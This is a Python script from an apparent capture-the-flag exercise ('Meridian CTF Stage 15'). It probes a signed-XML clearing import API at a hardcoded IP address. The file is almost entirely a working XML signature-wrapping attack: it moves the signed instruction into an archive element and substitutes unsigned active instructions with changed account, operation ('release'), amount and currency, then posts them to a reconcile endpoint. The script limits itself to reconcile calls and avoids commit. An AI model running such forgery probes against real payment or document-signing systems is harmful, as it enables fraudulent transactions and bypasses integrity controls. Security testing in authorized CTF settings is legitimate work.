#!/usr/bin/env python3
"""Meridian CTF Stage 15: isolate active posting field validation.

Usage (Windows): py stage15_posting_fields.py 89.108.127.99 8097
Offline:         py stage15_posting_fields.py --offline original.xml

Only reads the signed document and POSTs to /api/imports/reconcile. NEVER calls commit.
Does not store raw XML, cookies, signatures, or tokens in the output report.
For an organizer-authorized CTF target only.
"""

import argparse
import datetime as dt
import json
from pathlib import Path
import re
import sys
import time
import urllib.error
import urllib.request

DOC = '/api/documents/CLR-2610-071.xml'
RECONCILE = '/api/imports/reconcile'
SIGNED_PATTERN = re.compile(rb'<m:Instruction\s+Id="INST-071-A">[\s\S]*?</m:Instruction>')
PACKAGE = b'<m:Package>CLR-2610-071</m:Package>'


def replace_once(src: bytes, old: bytes, new: bytes) -> bytes:
    count = src.count(old)
    if count != 1:
        raise ValueError(f'Expected exactly one occurrence of {old[:60]!r}, got {count}')
    return src.replace(old, new, 1)


def build_cases(src: bytes):
    match = SIGNED_PATTERN.search(src)
    if not match:
        raise ValueError('Signed instruction INST-071-A not found')
    signed = match.group(0)
    old_operations = b'<m:Operations>' + signed + b'</m:Operations>'
    if src.count(old_operations) != 1 or src.count(b'<m:Extensions/>') != 1:
        raise ValueError('Unexpected source structure; stop')
    cases = [('original_control', src)]
    # Change one active posting field per variant, keeping Batch and signed bytes fixed.
    specs = [
        ('identity_wrapped', 'OPS-DAILY-01', 'reconcile', '0.00', 'PLN'),
        ('account_unrecognized', 'QA-PREVIEW-ONLY', 'reconcile', '0.00', 'PLN'),
        ('account_archive', 'ESCROW-AUDIT-71', 'reconcile', '0.00', 'PLN'),
        ('operation_release', 'OPS-DAILY-01', 'release', '0.00', 'PLN'),
        ('archive_account_release', 'ESCROW-AUDIT-71', 'release', '0.00', 'PLN'),
        ('amount_nonzero', 'OPS-DAILY-01', 'reconcile', '1248530.00', 'PLN'),
        ('currency_eur', 'OPS-DAILY-01', 'reconcile', '0.00', 'EUR'),
        ('operation_unknown', 'OPS-DAILY-01', 'qa-unknown', '0.00', 'PLN'),
    ]
    for name, account, operation, amount, currency in specs:
        active = (f'<m:Instruction Id="INST-071-PROBE"><m:Batch>CLR-2610-071</m:Batch>'
                  f'<m:Account>{account}</m:Account><m:Operation>{operation}</m:Operation>'
                  f'<m:Amount>{amount}</m:Amount><m:Currency>{currency}</m:Currency>'
                  f'</m:Instruction>').encode('ascii')
        xml = replace_once(src, old_operations,
                           b'<m:Operations>' + active + b'</m:Operations>')
        xml = replace_once(xml, b'<m:Extensions/>',
                           b'<m:Extensions><m:Archive>' + signed
                           + b'</m:Archive></m:Extensions>')
        if xml.count(signed) != 1 or xml.count(b'Id="INST-071-A"') != 1:
            raise ValueError(f'Signed node changed in {name}')
        if xml.count(b'<m:Batch>CLR-2610-071</m:Batch>') != 2:
            raise ValueError(f'Unexpected active batch in {name}')
        cases.append((name, xml))
    return cases


def make_request(base: str, path: str, body=None):
    method = 'POST' if body is not None else 'GET'
    headers = {'User-Agent': 'Meridian-CTF-Posting-Fields/1.0',
               'Accept': 'application/json, */*'}
    if body is not None:
        headers['Content-Type'] = 'application/xml'
    req = urllib.request.Request(base + path, data=body, headers=headers,
                                 method=method)
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(req, timeout=16) as resp:
            return resp.status, resp.read(300000)
    except urllib.error.HTTPError as ex:
        return ex.code, ex.read(300000)


def sanitize(raw):
    try:
        obj = json.loads(raw.decode('utf-8', 'replace'))
    except ValueError:
        return {'detail': '(non-JSON body omitted)', 'token_returned': False}
    if not isinstance(obj, dict):
        return {'detail': '(unexpected response omitted)', 'token_returned': False}
    return {
        'ok': obj.get('ok') if isinstance(obj.get('ok'), bool) else None,
        'error': str(obj.get('error', ''))[:160],
        'detail': str(obj.get('detail', ''))[:240],
        'token_returned': bool(obj.get('reconciliation_token')),
    }


def main():
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument('host', nargs='?', default='89.108.127.99')
    p.add_argument('port', nargs='?', type=int, default=8097)
    p.add_argument('--offline', type=Path)
    p.add_argument('--delay', type=float, default=2.0)
    p.add_argument('--output', type=Path,
                   default=Path('meridian_stage15_summary.json'))
    a = p.parse_args()
    if not re.fullmatch(r'[A-Za-z0-9.\-]+', a.host) or not 1 <= a.port <= 65535:
        p.error('Invalid host or port')
    if not 0 <= a.delay <= 30:
        p.error('Delay out of range')
    base = f'http://{a.host}:{a.port}'
    if a.offline:
        source = a.offline.read_bytes()
    else:
        try:
            status, source = make_request(base, DOC)
        except Exception as exc:
            print('Source download failed:', exc)
            return 2
        if status != 200:
            print('Source HTTP', status, '— stop')
            return 2
    if b'<ds:SignatureValue>' not in source:
        print('Unexpected source: missing SignatureValue')
        return 2
    try:
        cases = build_cases(source)
    except ValueError as exc:
        print('XML generation aborted:', exc)
        return 2
    if a.offline:
        for name, xml in cases:
            print(f'{name:30} bytes={len(xml)}, signed_id_count={xml.count(b"INST-071-A")}')
        print('Offline check completed. No network calls.')
        return 0
    report = {
        'stage': 15,
        'utc': dt.datetime.now(dt.timezone.utc).isoformat(),
        'hypothesis': 'Do Account, Operation, Amount, Currency have a distinct validation gate before historic authorization?',
        'note': 'GET source and POST reconcile only. No commit; no raw XML or tokens saved.',
        'results': [],
    }
    for index, (name, xml) in enumerate(cases):
        if index:
            time.sleep(a.delay)
        try:
            status, body = make_request(base, RECONCILE, xml)
        except Exception as exc:
            print(name, 'connection error:', exc)
            break
        info = sanitize(body)
        report['results'].append({'name': name, 'status': status, **info})
        print(f'{name:30} HTTP {status} {info.get("detail") or info.get("error")}')
        if status == 429:
            print('Rate limiting detected, stopping.')
            break
        if info['token_returned']:
            print('Reconciliation token returned; stopping WITHOUT commit.')
            break
    a.output.write_text(json.dumps(report, ensure_ascii=False, indent=2) + '\n',
                        encoding='utf-8')
    print('Saved:', a.output.resolve())
    return 0


if __name__ == '__main__':
    sys.exit(main())
